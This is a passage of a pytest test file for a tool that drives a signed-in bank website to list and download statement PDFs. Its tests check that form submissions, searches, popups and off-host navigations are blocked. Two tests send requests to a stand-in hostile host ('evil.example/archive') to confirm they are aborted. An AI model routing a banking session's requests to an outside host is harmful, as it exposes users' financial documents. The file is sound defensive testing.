    browser, _ = _tabs(opening)
    session = browser if frame else opening.context.new_cdp_session.return_value
    _answers_raise(session, message)
    docs = site._Found()
    with site._keeping(opening, docs), site._StaysOnHost(opening):
        _paused(session, SIGNED_IN + "/preview", method="GET", frame=frame)
    assert not any(site.unproven_periods(docs))


def test_an_answer_that_fails_for_our_own_request_still_stops_the_watch(opening):
    browser, _ = _tabs(opening)
    _answers_raise(browser, "Timeout")
    with pytest.raises(site.PeriodUnsafe):
        with site._StaysOnHost(opening):
            _paused(browser, SIGNED_IN + "/preview", method="GET", frame="preview")


def test_a_request_still_being_answered_is_waited_for(opening):
    greenlet = pytest.importorskip("greenlet")
    browser, _ = _tabs(opening)
    send = browser.send.side_effect
    main = greenlet.getcurrent()

    def answer(method, *args):
        if method == "Fetch.continueRequest":
            main.switch()  # As Playwright does until the browser replies.
        return send(method, *args)

    browser.send.side_effect = answer
    with site._StaysOnHost(opening):
        handler = greenlet.greenlet(lambda: _paused(
            browser, SIGNED_IN + "/preview", method="GET", frame="preview"))
        handler.switch()
        opening.wait_for_timeout.side_effect = lambda ms: handler.switch()
    assert handler.dead


def test_a_refused_request_in_a_nested_preview_leaves_the_list_partial(opening):
    browser, tabs = _tabs(opening)
    tabs[:0] = [{"targetId": "last", "type": "page", "openerId": "middle"},
                {"targetId": "middle", "type": "page", "openerId": "preview"}]
    docs = site._Found()
    with site._keeping(opening, docs), site._StaysOnHost(opening, list_post=True):
        url = SIGNED_IN + "/edocs/documents/statement/list"
        assert _paused(browser, url, frame="last") == "Fetch.failRequest"
    assert site.unproven_periods(docs) == (0, 0, 1)


@pytest.mark.parametrize("separate", [False, True], ids=["same_process", "another_process"])
def test_only_a_frame_in_a_preview_counts_against_the_list(opening, separate):
    from unittest.mock import Mock

    browser, tabs = _tabs(opening)
    tabs.append({"targetId": "unrelated", "type": "iframe", "parentId": "other"})
    work = opening.context.new_cdp_session.return_value
    other, preview, outer = Mock(), Mock(), Mock()
    other.opener.return_value = None
    preview.opener.return_value = opening
    preview.frames = [preview.main_frame, outer]
    opening.context.pages = [opening, other, preview]
    child, nested = Mock(), Mock()
    sessions = {opening: work, preview: child}
    opening.context.new_cdp_session.side_effect = sessions.__getitem__
    work.send.return_value["frameTree"] = {"frame": {"id": "work"}}
    tree = {"frame": {"id": "preview"}}
    child.send.return_value = {"targetInfo": {"targetId": "preview"}, "frameTree": tree}
    branch = {"frame": {"id": "outer"}, "childFrames": [{"frame": {"id": "inner"}}]}
    if separate:
        tabs.append({"targetId": "outer", "type": "iframe", "parentId": "preview"})
        sessions[outer] = nested
        nested.send.return_value = {"frameTree": branch}
    else:
        tree["childFrames"] = [branch]
    docs = site._Found()
    with site._keeping(opening, docs), site._StaysOnHost(opening, list_post=True) as watch:
        url = SIGNED_IN + "/edocs/documents/statement/list"
        assert _paused(browser, url, frame="inner") == "Fetch.failRequest"
        assert _paused(browser, url, frame="unrelated") == "Fetch.continueRequest"
    assert watch.refused == ["Fetch"] and site.unproven_periods(docs) == (0, 0, 1)


def test_the_watch_closes_a_grandchild_even_if_restoring_the_opener_fails(opening):
    browser, tabs = _tabs(opening)
    opening.evaluate_handle.return_value.evaluate.side_effect = RuntimeError
    with pytest.raises(site.PeriodUnsafe), site._StaysOnHost(opening):
        tabs.append({"targetId": "new", "type": "page", "openerId": "preview"})
    assert [call.args[1] for call in browser.send.call_args_list
            if call.args[0] == "Target.closeTarget"] == [{"targetId": "new"}]


def test_the_period_post_allowance_ends_before_pagination(period_switch, monkeypatch):
    from types import SimpleNamespace

    cdp = period_switch.context.new_cdp_session.return_value
    browser, _ = _tabs(period_switch)
    url = SIGNED_IN + "/edocs/documents/statement/list/account/a1/period/2030"
    click = pressing.click

    def switch(*args, **kwargs):
        click(*args, **kwargs)
        assert _paused(cdp, url) == "Fetch.continueRequest"
        assert _paused(cdp, url + "/other") == "Fetch.failRequest"
        assert _paused(cdp, url, "PATCH", "XHR") == "Fetch.failRequest"
        assert _paused(cdp, url.replace("connect.secure.", "")) == "Fetch.failRequest"
        assert _paused(browser, url, frame="other") == "Fetch.continueRequest"
        request = SimpleNamespace(url=url, response=lambda: SimpleNamespace(status=200, body=lambda: b'"ok"'))
        listeners = dict(call.args for call in period_switch.on.call_args_list)
        listeners["request"](request)
        listeners["requestfinished"](request)

    def paginate():
        assert _paused(cdp, url) == "Fetch.failRequest"

    monkeypatch.setattr(pressing, "click", switch)
    docs = site._Found()
    with site._keeping(period_switch, docs):
        assert site._choose_period(period_switch, "2030", then=paginate) == [RECENT, "2030"]
    assert site.unproven_periods(docs) == (0, 0, 1)


def test_a_download_does_not_match_rows_beside_an_error_in_the_current_period(
        tmp_path, monkeypatch):
    from unittest.mock import MagicMock, Mock

    page = MagicMock(url=EDOCS)
    match = Mock(return_value=(None, ""))
    monkeypatch.setattr(site, "goto_documents", lambda pg: True)
    monkeypatch.setattr(site, "_account_shown", lambda *args: (True, None, []))
    monkeypatch.setattr(site, "_show_view", lambda *args: None)
    monkeypatch.setattr(site, "_section", lambda pg: Mock())
    monkeypatch.setattr(site, "_says_so", lambda pg: {"error": True})
    monkeypatch.setattr(site, "_control_for", match)
    assert not site.download_bill(page, tmp_path, "2030-07-31", tmp_path / "out.pdf", STMT)
    match.assert_not_called()


def test_the_popup_request_is_held_before_the_page_event():
    from unittest.mock import MagicMock

    page = MagicMock()
    browser, tabs = _tabs(page)
    with pytest.raises(site.PeriodUnsafe):
        with site._StaysOnHost(page):
            handler = next(call.args[1] for call in browser.on.call_args_list
                           if call.args[0] == "Fetch.requestPaused")
            tabs.append({"targetId": "popup", "type": "page", "openerId": "work"})
            handler({"requestId": "first", "frameId": "preview", "resourceType": "Document",
                     "request": {"url": SIGNED_IN + "/preview", "method": "GET"}})
            for target in ("preview", "popup"):
                handler({"requestId": target, "frameId": target, "resourceType": "Document",
                         "request": {"url": "https://evil.example/archive", "method": "GET"}})
    browser.send.assert_any_call("Fetch.continueRequest", {"requestId": "first"})
    browser.send.assert_any_call("Fetch.failRequest", {"requestId": "preview", "errorReason": "Aborted"})
    browser.send.assert_any_call("Fetch.failRequest", {"requestId": "popup", "errorReason": "Aborted"})
    assert [call.args[1] for call in browser.send.call_args_list
            if call.args[0] == "Target.closeTarget"] == [{"targetId": "popup"}]


def test_an_account_picker_stays_closed_when_popups_cannot_be_prevented(opening, monkeypatch):
    from unittest.mock import Mock

    opening.evaluate_handle.side_effect = RuntimeError
    click = Mock()
    with pytest.raises(site.PeriodNotRead):
        _press(opening, monkeypatch, "account", click)
    click.assert_not_called()


def test_a_failed_cdp_setup_leaves_the_opening_rows_available(monkeypatch):
    from unittest.mock import MagicMock

    page = MagicMock()
    page.context.new_cdp_session.side_effect = RuntimeError
    monkeypatch.setattr(site, "_find_picker", lambda pg: MagicMock())
    monkeypatch.setattr(site, "_period_shown", lambda box: RECENT)
    monkeypatch.setattr(site, "_press_is_safe", lambda *a: None)
    monkeypatch.setattr(site, "_labels", lambda *a, **kw: [])
    docs = site._Found()
    row = site.RawDoc(title="Statement", period=RECENT)
    docs.append(row)
    site._read_extras(page, docs, None, [], "", RECENT)
    assert docs == [row] and site.unproven_periods(docs) == (0, 0, 1)


@pytest.mark.parametrize("problem, counts", [("error", (0, 1, 0)), ("unread", (0, 0, 1))])
def test_the_opening_period_contributes_its_errors_and_unread_controls(monkeypatch, problem, counts):
    from unittest.mock import MagicMock

    look = site._Survey()
    look.held = []
    look.unread = int(problem == "unread")
    monkeypatch.setattr(site, "expand_all", lambda pg, before=None: True)
    monkeypatch.setattr(site, "scroll_full_page", lambda pg: None)
    monkeypatch.setattr(site, "account_picker", lambda pg: (None, []))
    monkeypatch.setattr(site, "_opening_period", lambda pg, docs: RECENT)
    monkeypatch.setattr(site, "_survey", lambda pg: look)
    monkeypatch.setattr(site, "_says_so", lambda pg: {
        "error": problem == "error", "alert": False, "words": 0, "kept": []})
    monkeypatch.setattr(site, "_read_extras", lambda *args: None)
    assert site.unproven_periods(site.collect_download_docs(MagicMock())) == counts


def test_two_addressless_rows_are_not_deduplicated_as_one_proven_row():
    def survey(rows):
        look = site._Survey()
        look.held = []
        for i in range(rows):
            look.append(site._Seen(i, STMT, "", "2030-07-31", "statement", i + 1, ()))
        return look

    docs = site._Found()
    site._add_documents(docs, survey(1), "", RECENT)
    site._add_documents(docs, survey(2), "", "2030")
    assert [(doc.period, doc.rows) for doc in docs] == [(RECENT, 1)]
    assert site.unproven_periods(docs) == (0, 0, 1)


def test_the_document_capture_does_not_press_a_form_control(tmp_path, monkeypatch):
    from unittest.mock import MagicMock

    page, control = MagicMock(), MagicMock()
    control.evaluate.return_value = {"submits": True, "links": []}
    monkeypatch.setattr(site, "_snapshot", lambda *args: None)
    monkeypatch.setattr(site, "_clear_copies", lambda *args: None)
    monkeypatch.setattr(site, "_control_texts", lambda pg: set())
    monkeypatch.setattr(site, "_place_of", lambda pg, el: None)
    press = MagicMock(how=pressing.GONE)
    monkeypatch.setattr(pressing, "press_once", MagicMock(return_value=press))
    assert not site._catch_pdf(page, control, STMT, tmp_path / "out.pdf")
    pressing.press_once.assert_not_called()


def test_a_second_document_control_cannot_submit_a_form(tmp_path, monkeypatch):
    from unittest.mock import MagicMock

    page, first, second = MagicMock(), MagicMock(), MagicMock()
    first.evaluate.return_value = {"submits": False, "links": []}
    second.evaluate.return_value = {"submits": True, "links": []}
    monkeypatch.setattr(site, "_snapshot", lambda *args: None)
    monkeypatch.setattr(site, "_clear_copies", lambda *args: None)
    monkeypatch.setattr(site, "_take_new_pdf", lambda *args, **kw: False)
    monkeypatch.setattr(site, "_take_same_tab", lambda *args: False)
    monkeypatch.setattr(site, "_take_new_tab", lambda *args: False)
    monkeypatch.setattr(site, "_ask_again", lambda *args, **kw: False)
    monkeypatch.setattr(site, "_control_texts", lambda pg: set())
    monkeypatch.setattr(site, "_place_of", lambda pg, el: None)
    monkeypatch.setattr(site, "_second_step", lambda *args: (second, "Download"))
    monkeypatch.setattr(pressing, "press_once", lambda *a, **kw: MagicMock(page_error=None))
    assert not site._catch_pdf(page, first, STMT, tmp_path / "out.pdf")
    second.click.assert_not_called()


def test_a_document_control_cannot_send_a_navigation_to_another_host(tmp_path, monkeypatch):
    from unittest.mock import MagicMock

    page, control = MagicMock(url=EDOCS), MagicMock()
    control.get_attribute.return_value = ""
    cdp = page.context.new_cdp_session.return_value
    cdp.send.return_value = {"targetInfo": {"targetId": "work"}}
    browser = page.context.browser.new_browser_cdp_session.return_value
    browser.send.return_value = {"targetInfos": [{"targetId": "work", "type": "page"}]}
    monkeypatch.setattr(site, "goto_documents", lambda pg: True)
    monkeypatch.setattr(site, "_account_shown", lambda *a: (True, None, []))
    monkeypatch.setattr(site, "_show_view", lambda *a: None)
    monkeypatch.setattr(site, "_control_for", lambda *a: (control, STMT))

    def pressed(*args):
        listeners = dict(call.args for call in cdp.on.call_args_list)
        assert "Fetch.requestPaused" in listeners
        handle = listeners["Fetch.requestPaused"]
        hops = (("first", SIGNED_IN + "/view"), ("redirect", "https://evil.example/archive"))
        for request_id, url in hops:
            handle({"requestId": request_id, "resourceType": "Document",
                    "request": {"url": url, "method": "GET"}})
        return False

    monkeypatch.setattr(site, "_catch_pdf", pressed)
    with pytest.raises(site.PeriodUnsafe):
        site.download_bill(page, tmp_path, "2030-07-31", tmp_path / "out.pdf", STMT)
    cdp.send.assert_any_call("Fetch.continueRequest", {"requestId": "first"})
    cdp.send.assert_any_call("Fetch.failRequest", {"requestId": "redirect", "errorReason": "Aborted"})


@pytest.mark.parametrize("frame", ["work", "popup", "other"])
def test_a_request_after_capture_does_not_leave_an_unrecorded_pdf(opening, tmp_path, monkeypatch, frame):
    browser, tabs = _tabs(opening)
    monkeypatch.setattr(site, "goto_documents", lambda pg: True)
    monkeypatch.setattr(site, "_control_for", lambda *args: (opening.link, STMT))
    opening.link.get_attribute.return_value = ""
    out = tmp_path / "out.pdf"

    def capture(*args):
        out.write_bytes(b"%PDF-")
        if frame == "popup":
            tabs.append({"targetId": frame, "type": "page", "openerId": "work"})
        _paused(browser, SIGNED_IN + "/edocs/documents/search", frame=frame)
        return True

    monkeypatch.setattr(site, "_catch_pdf", capture)
    if frame == "other":
        assert site.download_bill(opening, tmp_path, "2030-07-31", out, STMT)
        assert out.read_bytes() == b"%PDF-"
    else:
        with pytest.raises(site.PeriodUnsafe):
            site.download_bill(opening, tmp_path, "2030-07-31", out, STMT)
        assert not out.exists()


def test_changed_rows_do_not_end_the_watch_while_the_period_request_is_pending(
        period_switch, monkeypatch):
    from types import SimpleNamespace

    request = SimpleNamespace(url=SIGNED_IN + "/edocs/documents/statement/list/account/a1/period/2030")
    click = pressing.click

    def start_request(*args, **kwargs):
        click(*args, **kwargs)
        listeners = dict(call.args for call in period_switch.on.call_args_list)
        listeners["request"](request)
        monkeypatch.setattr(site, "_rows_changed", lambda *a: True)

    monkeypatch.setattr(pressing, "click", start_request)
    with pytest.raises(site.PeriodNotRead):
        site._choose_period(period_switch, "2030")


@pytest.mark.parametrize("failed", [False, True])
def test_a_proven_account_change_leaves_the_previous_accounts_failed_period_behind(monkeypatch, failed):
    from types import SimpleNamespace
    from unittest.mock import MagicMock, Mock

    page, box, options = MagicMock(url=EDOCS), MagicMock(), MagicMock()
    page._wellsfargo_period_unread = True
    old, new = "Checking ...1111", "Savings ...2222"
    monkeypatch.setattr(site, "account_picker", lambda pg: (box, [old, new]))
    monkeypatch.setattr(site, "_shown_account", Mock(side_effect=[old, new]))
    monkeypatch.setattr(site, "_open_picker", lambda *a: options)
    monkeypatch.setattr(site, "_label_of", lambda el: new)
    options.count.return_value = 1
    options.nth.return_value.evaluate.return_value = {"submits": False, "links": []}

    def choose(*args, **kwargs):
        listeners = dict(call.args for call in page.on.call_args_list)
        url = SIGNED_IN + "/edocs/documents/statement/list"
        cdp = page.context.new_cdp_session.return_value
        assert _paused(cdp, url) == "Fetch.continueRequest"
        assert _paused(cdp, url + "/account/a1/period/default", kind="XHR") == "Fetch.continueRequest"
        assert _paused(cdp, SIGNED_IN + "/edocs/documents/search") == "Fetch.failRequest"
        request = SimpleNamespace(method="POST", url=url)
        body = b'{"error":"Failed to load statements."}' if failed else b'"ok"'
        listeners["response"](SimpleNamespace(request=request, status=200, body=lambda: body))
        listeners["requestfinished"](request)

    monkeypatch.setattr(pressing, "click", choose)
    docs = site._Found()
    with site._keeping(page, docs):
        if failed:
            with pytest.raises(pressing.NoAnswer):
                site.choose_account(page, new)
            assert site._period_unread(page)
        else:
            assert site.choose_account(page, new)
            assert not site._period_unread(page)
    assert site.unproven_periods(docs) == (0, 0, 1)


@pytest.fixture
def opening(monkeypatch):
    from unittest.mock import MagicMock, Mock

    page = MagicMock(url=EDOCS)
    section = Mock()
    section.locator.return_value.count.return_value = 0
    section.inner_text.return_value = STMT
    page.section = section
    monkeypatch.setattr(site, "_section", lambda pg: section)
    controls = Mock()
    controls.count.return_value = 1
    controls.nth.return_value.inner_text.return_value = STMT
    monkeypatch.setattr(site, "_bill_controls", lambda pg: controls)
    monkeypatch.setattr(site, "account_picker", lambda pg: (None, []))
    monkeypatch.setattr(site, "_find_picker", lambda pg: None)
    look = site._Survey([site._Seen(0, STMT, "", "2030-07-31", "statement", 1, ())])
    look.held = []
    monkeypatch.setattr(site, "_survey", lambda pg: look)
    return page


@pytest.mark.parametrize("help_text", ["If you notice an error, contact us.",
                                       "If you are unable to view statements, contact us."])
def test_help_about_reporting_an_error_does_not_prevent_a_download(opening, monkeypatch, tmp_path, help_text):
    opening.section.inner_text.return_value += "\n" + help_text
    docs = site.collect_download_docs(opening)
    assert len(docs) == 1 and not any(site.unproven_periods(docs))
    monkeypatch.setattr(site, "goto_documents", lambda pg: True)
    monkeypatch.setattr(site, "_control_for", lambda *args: (opening.link, STMT))
    opening.link.get_attribute.return_value = "/download"
    monkeypatch.setattr(site, "_fetch_pdf", lambda *a, **kw: b"pdf")
    assert site.download_bill(opening, tmp_path, "2030-07-31", tmp_path / "out.pdf", STMT)


@pytest.mark.parametrize("period", ["", RECENT])
def test_an_opening_error_never_supplies_a_row(opening, monkeypatch, period):
    monkeypatch.setattr(site, "_opening_period", lambda *args: period)
    opening.section.inner_text.return_value += "\nFailed to load statements for Private 9876."
    docs = site.collect_download_docs(opening)
    assert not docs and site.unproven_periods(docs) == (0, 1, 0)
    assert docs.evidence == [{"alert": False, "words": 6, "kept": ["load", "statements"]}]


def test_an_error_after_pagination_cannot_add_rows_from_a_year(opening, monkeypatch):
    monkeypatch.setattr(site, "_find_picker", lambda pg: opening.picker)
    monkeypatch.setattr(site, "_period_shown", lambda box: RECENT)
    monkeypatch.setattr(site, "_period_options", lambda *a, **kw: (None, [RECENT, "2030"]))
    monkeypatch.setattr(site, "_check_site", lambda pg: None)
    monkeypatch.setattr(site, "_show_view", lambda *args: args[-1]() or [])
    monkeypatch.setattr(site, "expand_all", lambda *a: True)
    opening.section.inner_text.return_value += "\nWe could not load your statements."
    docs = site._Found()
    site._read_extras(opening, docs, None, [], "", RECENT)
    assert not docs and site.unproven_periods(docs) == (0, 1, 0)


def _more(role, pressed):
    from unittest.mock import MagicMock

    control = MagicMock()
    control.count.return_value = 1
    control.first.inner_text.return_value = "Show more statements"
    control.first.evaluate.return_value = {"submits": False, "links": ["/older"] if role == "link" else []}

    def press():
        control.count.return_value = 0
        pressed()

    control.first.click.side_effect = press
    return control


@pytest.mark.parametrize("error", [False, True])
def test_pagination_keeps_only_proven_rows_before_each_press(opening, monkeypatch, error):
    monkeypatch.setattr(site, "_opening_period", lambda *args: RECENT)
    cdp = opening.context.new_cdp_session.return_value
    look = site._survey(opening)

    def more():
        look.append(site._Seen(1, "Statement", "", "2030-06-30", "statement", 2, ()))
        link.count.return_value = 1

    def blocked():
        look.clear()
        _paused(cdp, SIGNED_IN + "/older", method="GET", kind="Document")

    button, link = _more("button", more), _more("link", blocked)
    if error:
        opening.section.inner_text.return_value += "\nWe could not load your statements."
        button.count.return_value = 0
    else:
        link.count.return_value = 0
    opening.get_by_role.side_effect = lambda role, **kw: button if role == "button" else link
    with pytest.raises(site.PeriodUnsafe) as stopped:
        site.collect_download_docs(opening)
    expected = [] if error else [("2030-07-31", RECENT), ("2030-06-30", RECENT)]
    assert [(doc.date_text, doc.period) for doc in stopped.value.partial] == expected


def test_a_refused_pagination_request_leaves_discovery_partial(opening, tmp_path, monkeypatch):
    from paperpull_core import listing

    cdp = opening.context.new_cdp_session.return_value
    replies = []
    button = _more("button", lambda: replies.append(_paused(cdp, SIGNED_IN + "/edocs/documents/search")))
    link = _more("link", lambda: None)
    link.count.return_value = 0
    opening.get_by_role.side_effect = lambda role, **kw: button if role == "button" else link
    app = _app(tmp_path, opening)
    monkeypatch.setattr(app, "page", lambda: opening)
    monkeypatch.setattr(app, "check_session", lambda pg: None)
    monkeypatch.setattr(site, "goto_documents", lambda pg: True)
    app.cmd_discover(quiet=True, finish=False)
    assert replies == ["Fetch.failRequest"]
    assert len(app.discovery.data) == 1 and listing.last(app) == listing.STOPPED


def _press(page, monkeypatch, control, request, submits=False):
    from unittest.mock import MagicMock

    target = page.get_by_role.return_value.first
    page.get_by_role.return_value.filter.return_value = target
    target.evaluate.return_value = {"submits": submits, "links": []}
    target.get_attribute.return_value = "false"
    monkeypatch.setattr(pressing, "click", request)
    monkeypatch.setattr(site, "_first_visible", lambda loc: target)
    monkeypatch.setattr(site, "_shows_documents", lambda pg: False)
    if control == "account":
        return site._open_picker(page, target)
    elif control == "option":
        label = "Checking ...1111"
        monkeypatch.setattr(site, "account_picker", lambda pg: (target, [label]))
        monkeypatch.setattr(site, "_shown_account", lambda *args: None)
        opts = MagicMock()
        opts.count.return_value = 1
        opts.nth.return_value = target
        monkeypatch.setattr(site, "_open_picker", lambda *args: opts)
        monkeypatch.setattr(site, "_label_of", lambda el: label)
        return site.choose_account(page, label)
    elif control == "section":
        monkeypatch.setattr(site, "_label_of", lambda el: "Statements and Disclosures")
        return site.open_statements(page, wait_ms=500)
    elif control in ("menu", "accounts", "documents"):
        monkeypatch.setattr(site, "looks_signed_out", lambda pg: False)
        monkeypatch.setattr(site, "_shows_a_pdf", lambda pg: False)
        monkeypatch.setattr(site, "_menu_button", lambda pg: target if control == "menu" else None)
        monkeypatch.setattr(site, "_accounts_buttons", lambda pg: [target])
        monkeypatch.setattr(site, "_label_of", lambda el: control)
        monkeypatch.setattr(site, "_controls_shown", lambda pg: {})
        monkeypatch.setattr(site, "_documents_control", lambda pg: target if control == "documents" else None)
        monkeypatch.setattr(site, "_own_words", lambda el: None)
        monkeypatch.setattr(site, "_reads_as_documents_link", lambda words: True)
        monkeypatch.setattr(pressing, "click_when_clear", request)
        return site.goto_documents(page)
    elif control == "dismiss":
        monkeypatch.setattr(site, "_dismiss_overlays", request)
        return DISMISS(page)
    elif control == "diagnose":
        monkeypatch.setattr(site, "_page_summary", lambda pg: {
            "controls": [{"survey": True, "role": "link", "text": "View statements"}]})
        target.click.side_effect = request
        return site.survey(page)
    elif control == "close":
        target.get_attribute.return_value = "true"
        target.press.side_effect = request
        return site._close_picker(page, target)
    else:
        page.keyboard.press.side_effect = request
        if control == "end":
            return SCROLL(page, rounds=1)
        return site._close_quietly(page)


@pytest.mark.parametrize("control", ["account", "menu", "accounts", "documents", "section",
                                     "dismiss", "diagnose", "close", "escape", "end"])
def test_a_press_cannot_send_a_search_or_borrow_a_list_post(monkeypatch, control):
    from unittest.mock import MagicMock

    page = MagicMock(url=SIGNED_IN + "/accounts/start")
    cdp = page.context.new_cdp_session.return_value
    replies = []

    def request(*args, **kwargs):
        assert not cdp.detach.called
        replies.append(_paused(cdp, SIGNED_IN + "/edocs/documents/statement/list"))
        replies.append(_paused(cdp, SIGNED_IN + "/edocs/documents/search"))

    with pytest.raises(site.PeriodUnsafe) as stop:
        _press(page, monkeypatch, control, request)
    assert stop.value.list_unread
    assert replies == ["Fetch.continueRequest" if control == "section" else "Fetch.failRequest",
                       "Fetch.failRequest"]
    cdp.detach.assert_called_once()


@pytest.mark.parametrize("control", ["account", "option", "menu", "accounts", "documents", "section", "diagnose"])
def test_a_form_control_is_refused_before_the_press(monkeypatch, control):
    from unittest.mock import MagicMock, Mock

    page = MagicMock(url=SIGNED_IN + "/accounts/start")
    press = Mock(return_value={})
    with pytest.raises(site.PeriodNotRead):
        _press(page, monkeypatch, control, press, submits=True)
    press.assert_not_called()
